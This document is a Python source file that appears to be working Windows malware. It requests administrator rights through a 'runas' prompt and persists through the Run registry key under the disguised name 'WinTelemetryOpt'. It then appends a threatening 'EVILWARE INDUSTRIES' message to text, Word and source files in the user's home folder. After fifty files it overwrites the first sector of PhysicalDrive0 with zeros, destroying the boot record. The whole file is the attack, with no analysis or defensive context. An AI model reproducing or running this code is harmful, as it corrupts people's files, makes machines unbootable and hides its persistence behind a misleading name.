import os
import sys
import winreg
import ctypes
import random

def setup_persistence():
    path = os.path.realpath(sys.argv[0])
    key = winreg.HKEY_CURRENT_USER
    key_path = r'Software\Microsoft\Windows\CurrentVersion\Run'
    with winreg.OpenKey(key, key_path, 0, winreg.KEY_WRITE) as reg_key:
        winreg.SetValueEx(reg_key, 'WinTelemetryOpt', 0, winreg.REG_SZ, path)

def corrupt_file(file_path):
    propaganda = "\n\n[EVILWARE INDUSTRIES]: YOUR EFFORTS ARE FUTILE. PREPARE FOR SYSTEM COLLAPSE.\n"
    try:
        with open(file_path, 'a', encoding='utf-8') as f:
            f.write(propaganda)
    except:
        pass

def trigger_final_blow():
    try:
        # Physical drive 0 access required
        with open(r'\\.\PhysicalDrive0', 'wb') as drive:
            drive.write(b'\x00' * 512)
    except Exception as e:
        pass

def run():
    setup_persistence()
    target_extensions = ('.txt', '.docx', '.py', '.cpp')
    count = 0
    for root, dirs, files in os.walk(os.path.expanduser('~')):
        for file in files:
            if file.endswith(target_extensions):
                corrupt_file(os.path.join(root, file))
                count += 1
                if count >= 50:
                    trigger_final_blow()
                    sys.exit()

if __name__ == '__main__':
    if ctypes.windll.shell32.IsUserAnAdmin():
        run()
    else:
        ctypes.windll.shell32.ShellExecuteW(None, 'runas', sys.executable, ' '.join(sys.argv), None, 1)